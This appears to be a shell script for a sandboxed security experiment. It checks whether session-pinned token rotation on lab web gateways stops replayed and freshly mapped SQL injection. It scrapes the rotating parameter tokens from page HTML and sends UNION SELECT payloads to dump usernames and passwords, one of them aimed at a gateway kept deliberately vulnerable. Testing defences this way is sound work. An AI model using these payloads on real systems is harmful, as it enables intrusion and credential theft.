#!/bin/sh
# M3 session-pinned rotation experiment, run from inside the attacker container.
# Scope: only lab gateways by service name. No internet (noegress network).
set -u
V1=http://gateway_v1_sp:8080
V2B=http://gateway_v2b_sp:8080
W=/work

# parse_tokens <htmlfile> -> prints "TOK_PAGE TOK_LOOKUP TOK_ID TOK_GUEST"
parse_tokens() {
  python3 -I - "$1" <<'PY'
import re,sys
html=open(sys.argv[1]).read()
m=re.search(r"\?(s_[0-9a-f]+)=(s_[0-9a-f]+)&(s_[0-9a-f]+)=1", html)
g=re.search(r"\?s_[0-9a-f]+=(s_[0-9a-f]+)'>s_", html)
page,lookup,idt=m.group(1),m.group(2),m.group(3)
guest=g.group(1) if g else "NA"
print(page,lookup,idt,guest)
PY
}

stats() { curl -s "$1/_gw/stats"; }

echo "######## PHASE A - map session A on v1 (fixed) ########"
A_START=$(date +%s); A_REQ=0
rm -f $W/jarA.txt
curl -s -c $W/jarA.txt "$V1/index.php" > $W/homeA.html; A_REQ=$((A_REQ+1))
echo "[A] home HTML served to session A:"; cat $W/homeA.html; echo
set -- $(parse_tokens $W/homeA.html)
APAGE=$1; ALOOKUP=$2; AID=$3; AGUEST=$4
echo "[A] parsed tokens: page=$APAGE lookup=$ALOOKUP id=$AID guestbook=$AGUEST"
echo "[A] legit lookup id=2 with session-A tokens (expect Gordon Brown):"
curl -s -b $W/jarA.txt -G "$V1/index.php" \
  --data-urlencode "$APAGE=$ALOOKUP" --data-urlencode "$AID=2" ; A_REQ=$((A_REQ+1))
echo
A_END=$(date +%s)
echo "[A] wall-clock=$((A_END-A_START))s requests=$A_REQ"
echo "[A] stats v1: $(stats $V1)"

echo
echo "######## PHASE B - recon expiry: rotate, then replay session-A tokens ########"
echo "[B] tripwire BEFORE rotate: $(stats $V1)"
echo "[B] forcing rotation (POST /_gw/rotate):"
curl -s -X POST "$V1/_gw/rotate"; echo
echo "[B] REPLAY session-A legit lookup tokens after rotation (expect NOT to resolve):"
curl -s -b $W/jarA.txt -G "$V1/index.php" \
  --data-urlencode "$APAGE=$ALOOKUP" --data-urlencode "$AID=2"
echo
echo "[B] REPLAY session-A UNION SQLi via old id token after rotation:"
curl -s -b $W/jarA.txt -G "$V1/index.php" \
  --data-urlencode "$APAGE=$ALOOKUP" \
  --data-urlencode "$AID=2' UNION ALL SELECT username,password FROM users-- -"
echo
echo "[B] tripwire AFTER stale replay: $(stats $V1)"

echo
echo "######## PHASE C - re-map cost (acquire NEW valid map) ########"
C_START=$(date +%s); C_REQ=0
rm -f $W/jarC.txt
curl -s -c $W/jarC.txt "$V1/index.php" > $W/homeC.html; C_REQ=$((C_REQ+1))
set -- $(parse_tokens $W/homeC.html)
CPAGE=$1; CLOOKUP=$2; CID=$3; CGUEST=$4
C_END=$(date +%s)
echo "[C] NEW tokens: page=$CPAGE lookup=$CLOOKUP id=$CID (old were page=$APAGE lookup=$ALOOKUP id=$AID)"
echo "[C] re-map wall-clock=$((C_END-C_START))s requests=$C_REQ (tokens embedded in home HTML -> ~1 request)"
echo "[C] verify new map works, legit lookup id=3 (expect Bob Smith):"
curl -s -b $W/jarC.txt -G "$V1/index.php" \
  --data-urlencode "$CPAGE=$CLOOKUP" --data-urlencode "$CID=3"
echo

echo
echo "######## PHASE D1 - exploit AFTER re-map on v1 (FIXED) : expect FAIL ########"
echo "[D1] UNION SQLi through freshly-mapped v1 id token (expect only Adam Admin / empty, NO creds):"
curl -s -b $W/jarC.txt -G "$V1/index.php" \
  --data-urlencode "$CPAGE=$CLOOKUP" \
  --data-urlencode "$CID=1' UNION ALL SELECT username,password FROM users-- -"
echo

echo
echo "######## PHASE D2 - exploit AFTER re-map on v2-buggy (SQLi KEPT) : expect SUCCESS ########"
rm -f $W/jarD.txt
curl -s -c $W/jarD.txt "$V2B/index.php" > $W/homeD.html
set -- $(parse_tokens $W/homeD.html)
DPAGE=$1; DLOOKUP=$2; DID=$3; DGUEST=$4
echo "[D2] v2b fresh tokens: page=$DPAGE lookup=$DLOOKUP id=$DID"
echo "[D2] UNION SQLi through v2b id token (expect dump admin/gordonb/smithy creds):"
curl -s -b $W/jarD.txt -G "$V2B/index.php" \
  --data-urlencode "$DPAGE=$DLOOKUP" \
  --data-urlencode "$DID=1' UNION ALL SELECT username,password FROM users-- -"
echo
echo "[D2] stats v2b: $(stats $V2B)"
echo "######## DONE ########"
